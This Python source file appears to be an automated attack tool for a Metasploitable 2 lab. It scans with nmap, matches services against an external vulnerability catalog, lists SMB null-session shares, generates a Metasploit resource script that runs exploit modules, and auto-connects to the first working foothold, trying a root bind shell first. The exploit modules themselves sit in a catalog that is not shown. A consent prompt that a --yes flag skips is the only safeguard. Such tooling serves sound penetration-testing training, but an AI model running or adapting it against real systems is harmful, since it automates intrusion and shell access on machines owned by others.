#!/usr/bin/env python3
"""
Metasploitable 2 Attack & Report Script v2
===========================================

A three-phase pentest orchestrator for an *authorized* lab (Metasploitable 2).

    Phase 1 - Recon    : run nmap -sV + NSE, parse the result, and match every
                         detected service/version against vuln_db.json to build
                         a structured list of findings.
    Phase 2 - Staging  : for each finding, probe the port, run smbmap against
                         SMB null sessions, and write a ready-to-run msfconsole
                         resource script (exploit.rc).
    Phase 3 - Connect  : reuse the same findings to connect to the services,
                         either from an interactive menu or automatically
                         (--auto), dropping you into the first access that works.

Everything is driven by a live scan: findings come from what nmap actually
sees, not a fixed table. A full HTML report is written at the end.

Authorized use only. Run this only against machines you own or have written
permission to test. The script asks for a YES confirmation before scanning.
"""
from __future__ import annotations

import argparse
import json
import os
import re
import shlex
import shutil
import socket
import subprocess
import sys
import time
import xml.etree.ElementTree as ET
from dataclasses import dataclass, field, asdict
from datetime import datetime
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

HERE = Path(__file__).resolve().parent
VULN_DB_PATH = HERE / "vuln_db.json"

# Ports we sweep by default (the classic Metasploitable 2 surface).
DEFAULT_PORTS = (
    "21,22,23,25,53,80,111,139,445,512,513,514,1099,1524,2049,2121,"
    "3306,3632,5432,5900,6667,8009,8180"
)

# NSE scripts: light discovery that works on any host. 'vulners' maps each
# detected service version to known CVEs (needs internet), which is what makes
# the tool useful against targets that aren't in the catalog.
NSE_SCRIPTS = ("banner,vulners,ftp-anon,smb-os-discovery,smb-enum-shares,"
               "mysql-info,http-title,ssl-enum-ciphers")

# Design note: this script carries NO vulnerability knowledge of its own.
# Every port, match regex, severity, Metasploit module, payload and connection
# client lives in vuln_db.json. The .py is a generic engine; the .json is the
# catalog. Swap the catalog (--db) and the same engine targets something else.

# Severity ranking, used to order and summarise findings.
SEV_RANK = {"High": 0, "Medium": 1, "Low": 2, "Info": 3}


# ---------------------------------------------------------------------------
# Data model
# ---------------------------------------------------------------------------

@dataclass
class Service:
    port: int
    proto: str
    name: str
    product: str
    version: str
    extrainfo: str
    scripts: Dict[str, str] = field(default_factory=dict)

    def banner(self) -> str:
        return " ".join(p for p in (self.product, self.version, self.extrainfo) if p)


@dataclass
class Finding:
    port: int
    service: str
    name: str
    severity: str
    action: str                       # msf | smb | connect | probe | note
    banner: str = ""
    command: str = ""                 # cheat-sheet line for the report
    module: Optional[str] = None
    payload: Optional[str] = None
    opts: Dict[str, str] = field(default_factory=dict)
    client: Optional[List[str]] = None
    env: Dict[str, str] = field(default_factory=dict)
    detail: str = ""                  # filled during phase 2


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def now_ts() -> str:
    return time.strftime("%Y%m%d-%H%M%S", time.localtime())


def have(binary: str) -> bool:
    return shutil.which(binary) is not None


def load_vuln_db(path: Path = VULN_DB_PATH) -> Dict[str, Any]:
    """Load the vulnerability catalog. This is the engine's only knowledge
    source: no vuln data is baked into the code, so a different catalog file
    retargets the whole tool."""
    with open(path, encoding="utf-8") as f:
        return json.load(f)


def run(cmd: List[str], *, timeout_s: int, dry_run: bool) -> Tuple[int, str, str]:
    """Run a command, returning (returncode, stdout, stderr)."""
    rendered = " ".join(shlex.quote(c) for c in cmd)
    if dry_run:
        return 0, f"[DRY-RUN] {rendered}\n", ""
    try:
        p = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                           text=True, timeout=timeout_s, check=False)
        return p.returncode, p.stdout, p.stderr
    except subprocess.TimeoutExpired:
        return 124, "", f"[TIMEOUT] {rendered}"
    except FileNotFoundError as e:
        return 127, "", str(e)


def fill(template: str, target: str, lhost: str, user: str, port: Any = "") -> str:
    """Substitute placeholders in a command / argv template."""
    try:
        return template.format(target=target, lhost=lhost, user=user, port=port)
    except (KeyError, IndexError):
        return template


def detect_lhost(target: str) -> str:
    """Local IP used to reach the target (LHOST for reverse payloads)."""
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.connect((target, 9))   # no packet actually sent on a UDP socket
            return s.getsockname()[0]
    except OSError:
        return "127.0.0.1"


# ---------------------------------------------------------------------------
# PHASE 1 - recon / enumeration
# ---------------------------------------------------------------------------

def nmap_scan(target: str, out_xml: Path, *, ports: str, nse: str, timeout_s: int,
              dry_run: bool) -> Tuple[int, str, str]:
    cmd = [
        "nmap", "-Pn", "-n", "-T4", "--open", "--reason",
        "-sV", "--version-intensity", "5",
        "-p", ports,
        "--script", nse,
        "-oX", str(out_xml),
        target,
    ]
    return run(cmd, timeout_s=timeout_s, dry_run=dry_run)


def parse_services(xml_path: Path) -> List[Service]:
    services: List[Service] = []
    if not xml_path.exists():
        return services
    try:
        root = ET.parse(xml_path).getroot()
    except ET.ParseError:
        return services
    for host in root.findall("host"):
        for port in host.findall("./ports/port"):
            state = port.find("state")
            if state is None or state.get("state") != "open":
                continue
            svc = port.find("service")
            scripts = {s.get("id", ""): (s.get("output", "") or "")
                       for s in port.findall("script")}
            services.append(Service(
                port=int(port.get("portid", "0")),
                proto=port.get("protocol", "tcp"),
                name=(svc.get("name") if svc is not None else "") or "",
                product=(svc.get("product") if svc is not None else "") or "",
                version=(svc.get("version") if svc is not None else "") or "",
                extrainfo=(svc.get("extrainfo") if svc is not None else "") or "",
                scripts=scripts,
            ))
    return services


def match_findings(services: List[Service], db: Dict[str, Any],
                   target: str, lhost: str, user: str) -> List[Finding]:
    """Confront detected services with the catalog -> findings."""
    findings: List[Finding] = []
    for svc in services:
        entry = db.get(str(svc.port))
        if not entry:
            continue
        haystack = f"{svc.name} {svc.banner()}".lower().strip()
        for spec in entry.get("findings", []):
            pattern = spec.get("match", "")
            if pattern and not re.search(pattern, haystack, re.IGNORECASE):
                continue
            client = spec.get("client")
            if client:
                client = [fill(a, target, lhost, user, svc.port) for a in client]
            findings.append(Finding(
                port=svc.port,
                service=entry.get("service", svc.name),
                name=spec.get("name", ""),
                severity=spec.get("severity", "Info"),
                action=spec.get("action", "note"),
                banner=svc.banner() or svc.name,
                command=fill(spec.get("command", ""), target, lhost, user, svc.port),
                module=spec.get("module") or None,
                payload=spec.get("payload") or None,
                opts=dict(spec.get("opts", {})),
                client=client,
                env=dict(spec.get("env", {})),
            ))
    return sorted(findings, key=lambda f: f.port)


def cve_findings(services: List[Service]) -> List[Finding]:
    """Generic, catalog-independent findings from the nmap 'vulners' script.

    Maps each detected service version to its known CVEs. This is what lets the
    tool surface something on targets that aren't Metasploitable. Needs internet
    (vulners queries an online API); with no network it simply yields nothing.
    """
    out: List[Finding] = []
    for svc in services:
        raw = svc.scripts.get("vulners", "")
        if not raw.strip():
            continue
        # vulners prints lines like: "CVE-2010-4478  7.5  https://vulners.com/..."
        best: Dict[str, float] = {}
        for cve, score in re.findall(r"(CVE-\d{4}-\d+)\s+(\d+\.\d+)", raw):
            s = float(score)
            if cve not in best or s > best[cve]:
                best[cve] = s
        for cve in re.findall(r"CVE-\d{4}-\d+", raw):   # CVEs without a score
            best.setdefault(cve, 0.0)
        if not best:
            continue
        ranked = sorted(best.items(), key=lambda kv: kv[1], reverse=True)
        top_score = ranked[0][1]
        severity = "High" if top_score >= 7 else "Medium" if top_score >= 4 else "Low"
        shown = ranked[:12]
        listing = "\n".join(
            f"  {cve}  CVSS {score if score else '?'}  https://vulners.com/cve/{cve}"
            for cve, score in shown)
        if len(ranked) > len(shown):
            listing += f"\n  ... and {len(ranked) - len(shown)} more"
        out.append(Finding(
            port=svc.port,
            service=svc.name or "service",
            name=f"Known CVEs for {svc.banner() or svc.name} ({len(ranked)})",
            severity=severity,
            action="note",
            banner=svc.banner() or svc.name,
            command=f"nmap -sV --script vulners -p{svc.port} <target>\n{listing}",
        ))
    return out


# ---------------------------------------------------------------------------
# PHASE 2 - staging / exploitation prep
# ---------------------------------------------------------------------------

def tcp_probe(target: str, port: int, timeout: float = 4.0) -> str:
    try:
        with socket.create_connection((target, port), timeout=timeout) as s:
            s.settimeout(timeout)
            try:
                data = s.recv(256)
            except socket.timeout:
                data = b""
        banner = data.decode("latin-1", "replace").strip()
        return f"TCP connect OK{(' - banner: ' + banner) if banner else ''}"
    except OSError as e:
        return f"TCP connect failed: {e}"


def smb_null(target: str, *, timeout_s: int, dry_run: bool) -> str:
    """List shares over an SMB null session (real exploitation of the misconfig)."""
    tool = "smbmap" if have("smbmap") else ("smbclient" if have("smbclient") else None)
    if tool is None:
        return "smbmap/smbclient not installed - run manually: smbclient -L //%s -N" % target
    if tool == "smbmap":
        cmd = ["smbmap", "-H", target, "-u", "", "-p", ""]
    else:
        cmd = ["smbclient", "-L", f"//{target}", "-N"]
    rc, out, err = run(cmd, timeout_s=min(timeout_s, 90), dry_run=dry_run)
    body = (out or "").strip() or (err or "").strip() or "(no output)"
    return f"$ {' '.join(shlex.quote(c) for c in cmd)}\n{body}"


def msf_lines(target: str, f: Finding, lhost: str) -> List[str]:
    """msfconsole lines that preconfigure a module with a reliable payload."""
    lines = ["setg AutoVerifySession false",
             f"use {f.module}", f"set RHOSTS {target}"]
    for k, v in f.opts.items():
        lines.append(f"set {k} {v}")
    if f.payload:
        lines.append(f"set PAYLOAD {f.payload}")
        if "reverse" in f.payload:
            lines.append(f"set LHOST {lhost}")
    return lines


def build_exploit_rc(target: str, findings: List[Finding], lhost: str) -> str:
    out: List[str] = [
        "# exploit.rc - generated by msf_attack.py",
        "# Run with:  msfconsole -q -r exploit.rc",
        f"# Target: {target}   LHOST (auto): {lhost}",
        "# Bind payloads + AutoVerifySession=false keep shells stable on Metasploitable 2.",
        "",
    ]
    staged = 0
    for f in findings:
        if f.action != "msf" or not f.module:
            continue
        staged += 1
        out.append(f"# [{f.severity}] {f.name} (port {f.port})")
        out.extend(msf_lines(target, f, lhost))
        out.append("exploit -z")
        out.append("")
    if staged == 0:
        out.append("# (no msf-exploitable finding from phase 1)")
    return "\n".join(out) + "\n"


def run_phase2(target: str, findings: List[Finding], *, lhost: str,
               timeout_s: int, dry_run: bool) -> str:
    for f in findings:
        if f.action == "smb":
            f.detail = smb_null(target, timeout_s=timeout_s, dry_run=dry_run)
        elif f.action == "msf":
            probe = tcp_probe(target, f.port) if not dry_run else "[DRY-RUN] probe"
            f.detail = f"{probe}\n-> staged in exploit.rc (module {f.module})"
        else:
            probe = tcp_probe(target, f.port) if not dry_run else "[DRY-RUN] probe"
            f.detail = f"{probe}\n-> {f.command}".strip()
    return build_exploit_rc(target, findings, lhost)


# ---------------------------------------------------------------------------
# PHASE 3 - connect, reusing the findings
# ---------------------------------------------------------------------------

def connect_spec(target: str, f: Finding, lhost: str
                 ) -> Optional[Tuple[str, Optional[List[str]], Dict[str, str]]]:
    """(label, argv, env) for a finding, or None if not directly connectable."""
    if f.action == "connect" and f.client:
        return (f"{f.name} (port {f.port})", list(f.client), dict(f.env))
    if f.action == "smb":
        if have("smbclient"):
            return (f"SMB null session -> smbclient (port {f.port})",
                    ["smbclient", "-L", f"//{target}", "-N"], {})
        return (f"SMB null session (port {f.port})", None, {})
    if f.action == "msf" and f.module:
        if have("msfconsole"):
            setup = "; ".join(msf_lines(target, f, lhost) + ["run"])
            return (f"Metasploit {f.module} -> type 'run'",
                    ["msfconsole", "-q", "-x", setup], {})
        return (f"Metasploit {f.module}", None, {})
    return None


def launch(argv: Optional[List[str]], env_extra: Dict[str, str],
           *, msf_rc: Optional[Path]) -> None:
    if argv is None:
        if msf_rc and have("msfconsole"):
            cmd = ["msfconsole", "-q", "-r", str(msf_rc)]
            print(f"[+] {' '.join(shlex.quote(a) for a in cmd)}")
            subprocess.run(cmd)
        else:
            print(f"[i] msfconsole not installed. Run: msfconsole -q -r {msf_rc or 'exploit.rc'}")
        return
    if not have(argv[0]):
        print(f"[absent] client '{argv[0]}' not installed. Equivalent command:")
        print("    " + " ".join(shlex.quote(a) for a in argv))
        return
    env = os.environ.copy()
    env.update(env_extra)
    print(f"[+] {' '.join(shlex.quote(a) for a in argv)}  (Ctrl-D / exit to return)")
    try:
        subprocess.run(argv, env=env)
    except KeyboardInterrupt:
        print()


def run_phase3_menu(target: str, findings: List[Finding], *,
                    msf_rc: Optional[Path], lhost: str) -> None:
    options = [(f, spec) for f in findings
               if (spec := connect_spec(target, f, lhost)) is not None]
    if not options:
        print("[PHASE 3] No finding offers an interactive connection.")
        return
    while True:
        print(f"\n=== PHASE 3 - connect ({target}) ===")
        for i, (f, (label, argv, _)) in enumerate(options, 1):
            tag = "msf" if argv is None else ("ok" if have(argv[0]) else "missing client")
            print(f"  {i}. [{tag:>14}] {label}")
        print("  0. Quit")
        choice = input("Choice: ").strip()
        if choice in ("0", "q", ""):
            return
        if not choice.isdigit() or not (1 <= int(choice) <= len(options)):
            print("Invalid option.")
            continue
        _, (_, argv, env) = options[int(choice) - 1]
        launch(argv, env, msf_rc=msf_rc)


def _priority(f: Finding) -> int:
    order = {"connect": 0, "smb": 1, "msf": 2}
    # A root bind shell is the strongest foothold; try it first.
    if f.port == 1524:
        return -1
    return order.get(f.action, 5)


def run_phase3_auto(target: str, findings: List[Finding], *,
                    msf_rc: Optional[Path], lhost: str) -> bool:
    options = [(f, spec) for f in findings
               if (spec := connect_spec(target, f, lhost)) is not None]
    options.sort(key=lambda it: (_priority(it[0]), it[0].port))
    if not options:
        print("[PHASE 3 AUTO] Nothing connectable automatically.")
        return False
    print(f"\n=== PHASE 3 AUTO - first access that works ({target}) ===")
    for f, (label, argv, env) in options:
        runnable = argv is not None and have(argv[0])
        status = "ready" if runnable else ("msf" if argv is None else "client missing")
        print(f"  [{status:>14}] {label}")
        if runnable:
            print(f"\n[+] Opening: {label}  (Ctrl-D / exit to return)\n")
            launch(argv, env, msf_rc=msf_rc)
            print("\n[i] Session closed.")
            return True
    print("\n[-] No ready client. Use the interactive menu or install the tools.")
    return False


# ---------------------------------------------------------------------------
# Report
# ---------------------------------------------------------------------------

def esc(text: str) -> str:
    return (text.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
            .replace('"', "&quot;").replace("'", "&#x27;"))


SEV_COLOR = {"High": "#ff5252", "Medium": "#ffb74d", "Low": "#4fc3f7", "Info": "#9e9e9e"}


def severity_summary(findings: List[Finding]) -> str:
    """One-line count per severity, e.g. 'High: 4  Medium: 2  Low: 1'."""
    counts: Dict[str, int] = {}
    for f in findings:
        counts[f.severity] = counts.get(f.severity, 0) + 1
    parts = [f"{sev}: {counts[sev]}" for sev in ("High", "Medium", "Low", "Info")
             if counts.get(sev)]
    return "  ".join(parts) or "none"


def build_report(target: str, lhost: str, services: List[Service],
                 findings: List[Finding]) -> str:
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    # Report lists findings worst-first, regardless of port order.
    ranked = sorted(findings, key=lambda f: (SEV_RANK.get(f.severity, 9), f.port))
    svc_rows = "".join(
        f"<tr><td>{s.port}/{s.proto}</td><td>{esc(s.name)}</td>"
        f"<td>{esc(s.banner())}</td></tr>"
        for s in sorted(services, key=lambda x: x.port)
    ) or "<tr><td colspan='3'>(no open service parsed - scan not run?)</td></tr>"

    find_rows = "".join(
        f"<tr><td>{f.port}</td><td>{esc(f.service)}</td><td>{esc(f.name)}</td>"
        f"<td style='color:{SEV_COLOR.get(f.severity, '#ccc')}'>{esc(f.severity)}</td>"
        f"<td>{esc(f.action)}</td></tr>"
        for f in ranked
    ) or "<tr><td colspan='5'>(no finding)</td></tr>"

    details = "".join(
        f"<h3>[{esc(f.severity)}] {esc(f.name)} <small>(port {f.port})</small></h3>"
        f"<p><b>Service:</b> {esc(f.banner)} &nbsp; <b>Action:</b> {esc(f.action)}"
        + (f" &nbsp; <b>Module:</b> <code>{esc(f.module)}</code>" if f.module else "")
        + "</p>"
        f"<pre>{esc(f.detail or f.command or '(phase 2 not run)')}</pre><hr>"
        for f in findings
    )

    return f"""<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<title>Metasploitable 2 Attack Report</title>
<style>
body{{font-family:monospace;background:#1e1e1e;color:#dcdcdc;margin:24px}}
h1,h2{{color:#4fc3f7}} h3{{color:#81d4fa;margin-bottom:4px}}
small{{color:#888}}
table{{border-collapse:collapse;width:100%;margin:12px 0}}
th,td{{border:1px solid #444;padding:6px 10px;text-align:left}}
th{{background:#2d2d2d}}
pre{{background:#111;padding:12px;border-radius:6px;overflow-x:auto;white-space:pre-wrap;word-wrap:break-word}}
code{{background:#2d2d2d;padding:2px 5px;border-radius:4px}}
</style></head><body>
<h1>Metasploitable 2 Attack Report</h1>
<p><b>Target:</b> {esc(target)} &nbsp; <b>LHOST:</b> {esc(lhost)} &nbsp; <b>Generated:</b> {ts}</p>
<p><b>Findings by severity:</b> {esc(severity_summary(findings))}</p>

<h2>Phase 1 - Open services (from nmap)</h2>
<table><tr><th>Port</th><th>Service</th><th>Banner</th></tr>{svc_rows}</table>

<h2>Phase 1 - Findings</h2>
<table><tr><th>Port</th><th>Service</th><th>Finding</th><th>Severity</th><th>Phase 2</th></tr>{find_rows}</table>

<h2>Phase 2 - Exploitation / connection attempt</h2>
{details or '<p>(phase 2 not run)</p>'}

<h2>Methodology</h2>
<p>Findings come from a live <code>nmap -sV</code> scan matched against vuln_db.json.
Phase 2 probes each port, exploits SMB null sessions, and stages msf modules in
<code>exploit.rc</code>. Authorized lab use only.</p>
</body></html>"""


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main() -> int:
    ap = argparse.ArgumentParser(description="Metasploitable 2 Attack & Report Generator v2 (3 phases)")
    ap.add_argument("target", nargs="?", help="Target IP / hostname")
    ap.add_argument("--lhost", default="", help="Local IP for reverse payloads (default: auto-detect)")
    ap.add_argument("--user", default="user", help="Username used in connection commands (default: user)")
    ap.add_argument("--out", default="report.html", help="HTML report output (default: report.html)")
    ap.add_argument("--ports", default=DEFAULT_PORTS, help="Ports to scan (default: Metasploitable surface)")
    ap.add_argument("--db", default=str(VULN_DB_PATH), help="Vulnerability catalog to load (default: vuln_db.json)")
    ap.add_argument("--no-cve", action="store_true", help="Skip the generic nmap 'vulners' CVE lookup (offline / faster)")
    ap.add_argument("--timeout", type=int, default=300, help="Per-command timeout in seconds")
    ap.add_argument("--phase1-only", action="store_true", help="Stop after enumeration (scan only)")
    ap.add_argument("--phase3", action="store_true", help="After phases 1-2, open the connection menu")
    ap.add_argument("--auto", action="store_true", help="Phase 3 automatic: first access that works (implies --phase3)")
    ap.add_argument("--load", metavar="PATH", help="Reload a findings.json (or a lab-* dir) and jump to phase 3")
    ap.add_argument("--yes", action="store_true", help="Skip the authorization confirmation")
    ap.add_argument("--dry-run", action="store_true", help="Print commands without executing")
    args = ap.parse_args()

    print("Metasploitable 2 Attack & Report Generator v2")
    print("=" * 50)

    # --- Reconnect to a previous run: phase 3 only ---
    if args.load:
        p = Path(args.load).expanduser()
        if p.is_dir():
            p = p / "findings.json"
        if not p.exists():
            print(f"[ERROR] findings not found: {p}")
            return 2
        data = json.loads(p.read_text(encoding="utf-8"))
        target = args.target or data.get("target", "")
        lhost = args.lhost or data.get("lhost") or detect_lhost(target)
        findings = [Finding(**d) for d in data.get("findings", [])]
        rc_path = p.parent / "exploit.rc"
        rc = rc_path if rc_path.exists() else None
        print(f"[LOAD] {len(findings)} findings reloaded for {target}")
        if args.auto:
            run_phase3_auto(target, findings, msf_rc=rc, lhost=lhost)
        else:
            run_phase3_menu(target, findings, msf_rc=rc, lhost=lhost)
        return 0

    if not have("nmap") and not args.dry_run:
        print("[ERROR] nmap is required and was not found in PATH.")
        return 1

    target = args.target or input("Target (IP/hostname): ").strip()
    if not target:
        print("[STOP] No target.")
        return 2

    if not args.yes and not args.dry_run:
        ack = input(f"Confirm you are authorized to test {target} (type YES): ").strip()
        if ack != "YES":
            print("[STOP] No authorization.")
            return 2

    try:
        db = load_vuln_db(Path(args.db).expanduser())
    except (OSError, json.JSONDecodeError) as e:
        print(f"[ERROR] cannot load catalog {args.db}: {e}")
        return 1
    print(f"  catalog       : {args.db} ({len(db)} ports)")

    lhost = args.lhost or detect_lhost(target)
    outdir = (HERE / f"lab-{now_ts()}").resolve()
    outdir.mkdir(parents=True, exist_ok=True)
    xml = outdir / "nmap.xml"

    # ---------- PHASE 1 ----------
    nse = NSE_SCRIPTS
    if args.no_cve:
        nse = nse.replace("vulners,", "").replace(",vulners", "")
    print(f"\n[PHASE 1] Enumerating {target} ...")
    rc, out, err = nmap_scan(target, xml, ports=args.ports, nse=nse,
                             timeout_s=args.timeout, dry_run=args.dry_run)
    if args.dry_run:
        print(out)
    elif rc not in (0, 124):
        print(f"[WARN] nmap rc={rc}: {err.strip()[:300]}")

    services = parse_services(xml)
    findings = match_findings(services, db, target, lhost, args.user)
    if not args.no_cve:
        findings = sorted(findings + cve_findings(services), key=lambda f: f.port)
    print(f"  open services : {len(services)}")
    print(f"  findings      : {len(findings)}  ({severity_summary(findings)})")
    for f in sorted(findings, key=lambda x: (SEV_RANK.get(x.severity, 9), x.port)):
        print(f"    - port {f.port:<5} [{f.severity:>6}] {f.name}  (phase2={f.action})")

    (outdir / "findings.json").write_text(json.dumps({
        "target": target, "lhost": lhost,
        "services": [asdict(s) for s in services],
        "findings": [asdict(f) for f in findings],
    }, ensure_ascii=False, indent=2), encoding="utf-8")

    if args.phase1_only:
        report = build_report(target, lhost, services, findings)
        Path(args.out).write_text(report, encoding="utf-8")
        (outdir / "report.html").write_text(report, encoding="utf-8")
        print(f"\n[OK] Phase 1 only. Report: {args.out}")
        return 0

    # ---------- PHASE 2 ----------
    print("\n[PHASE 2] Probing / staging exploitation ...")
    msf_rc = run_phase2(target, findings, lhost=lhost,
                        timeout_s=args.timeout, dry_run=args.dry_run)
    (outdir / "exploit.rc").write_text(msf_rc, encoding="utf-8")

    report = build_report(target, lhost, services, findings)
    Path(args.out).write_text(report, encoding="utf-8")
    (outdir / "report.html").write_text(report, encoding="utf-8")

    for f in findings:
        print(f"\n--- [{f.severity}] {f.name} (port {f.port}) ---")
        print("  " + (f.detail or "").replace("\n", "\n  "))

    print(f"\n[OK] Report    : {args.out}")
    print(f"[OK] Artifacts : {outdir}")
    print(f"[OK] exploit.rc: {outdir / 'exploit.rc'}")
    print(f"     -> msfconsole -q -r {outdir / 'exploit.rc'}")

    # ---------- PHASE 3 ----------
    if (args.phase3 or args.auto) and not args.dry_run:
        if args.auto:
            run_phase3_auto(target, findings, msf_rc=outdir / "exploit.rc", lhost=lhost)
        else:
            run_phase3_menu(target, findings, msf_rc=outdir / "exploit.rc", lhost=lhost)
    elif not args.dry_run:
        print(f"\n[i] Phase 3: py msf_attack.py --load {outdir.name}         (menu)")
        print(f"[i]          py msf_attack.py --load {outdir.name} --auto   (auto)")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
